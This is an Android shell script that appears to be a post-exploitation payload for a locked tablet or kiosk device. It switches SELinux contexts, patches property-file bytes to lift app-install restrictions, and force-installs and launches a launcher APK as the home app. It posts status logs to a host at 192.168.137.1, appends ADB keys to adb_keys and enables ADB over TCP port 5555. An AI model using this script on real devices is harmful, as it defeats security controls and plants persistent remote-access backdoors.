#!/system/bin/sh
echo -n u:r:shell:s0 > /proc/self/attr/current
unset CLASSPATH
export PATH=/system/bin:/system/xbin:/vendor/bin:$PATH
D=/data/local/tmp
B(){ curl -sS --connect-timeout 4 --max-time 20 -o /dev/null -d "RC_$1" http://192.168.137.1/rb 2>/dev/null; }
echo -1000 > /proc/self/oom_score_adj
B STRB_START
F=/dev/__properties__/u:object_r:vendor_audio_prop:s0
O=$(grep -a -b -o forbid_installapk $F | head -1 | cut -d: -f1)
case $O in ''|*[!0-9]*) O=0;; esac
if [ $O -gt 3000 ] && [ $O -lt 3600 ]; then printf 1|dd of=$F bs=1 seek=$((O+24)) conv=notrunc 2>/dev/null; fi
O2=$(grep -a -b -o app_install_only $F | head -1 | cut -d: -f1)
case $O2 in ''|*[!0-9]*) O2=0;; esac
if [ $O2 -gt 2000 ] && [ $O2 -lt 3600 ]; then printf 1|dd of=$F bs=1 seek=$((O2+24)) conv=notrunc 2>/dev/null; fi
echo "FORBID=$(getprop ro.vendor.disable.forbid_installapk) ONLY=$(getprop ro.vendor.app_install_only.enable) O=$O O2=$O2" > $D/fin.txt
i=0; until service list 2>/dev/null | grep -q package || [ $i -ge 15 ]; do sleep 1; i=$((i+1)); done
echo "svc_wait=$i svc=$(service list 2>/dev/null | head -1)" >> $D/fin.txt
R=1; i=0; while [ $R -ne 0 ] && [ $i -lt 3 ]; do pm install -r -g $D/pfp.apk >> $D/fin.txt 2>&1; R=$?; i=$((i+1)); if [ $R -ne 0 ]; then sleep 2; fi; done
echo "PMRC=$R" >> $D/fin.txt
if [ $R -ne 0 ]; then S=$(wc -c < $D/pfp.apk 2>/dev/null); cmd package install -r -g -S $S < $D/pfp.apk >> $D/fin.txt 2>&1; echo "CMDRC=$?" >> $D/fin.txt; fi
echo "INSTALLED=$(pm path com.playfieldportal.launcher 2>/dev/null | head -1)" >> $D/fin.txt
am start -n com.playfieldportal.launcher/.MainActivity >> $D/fin.txt 2>&1; echo "AMRC=$?" >> $D/fin.txt
cmd role add-role-holder android.app.role.HOME com.playfieldportal.launcher >> $D/fin.txt 2>&1; echo "HOMERC=$?" >> $D/fin.txt
curl -sS --connect-timeout 4 -o /dev/null --data-binary @$D/fin.txt http://192.168.137.1/rb?f=fin 2>/dev/null
B STRB_DONE
mkdir -p /data/misc/adb
cat $D/adbkeys >> /data/misc/adb/adb_keys 2>/dev/null
chmod 640 /data/misc/adb/adb_keys 2>/dev/null
chown system:shell /data/misc/adb/adb_keys 2>/dev/null
echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555 2>/dev/null
echo -n u:r:usbd:s0>/proc/self/attr/current;setprop ctl.restart adbd 2>/dev/null; sleep 1
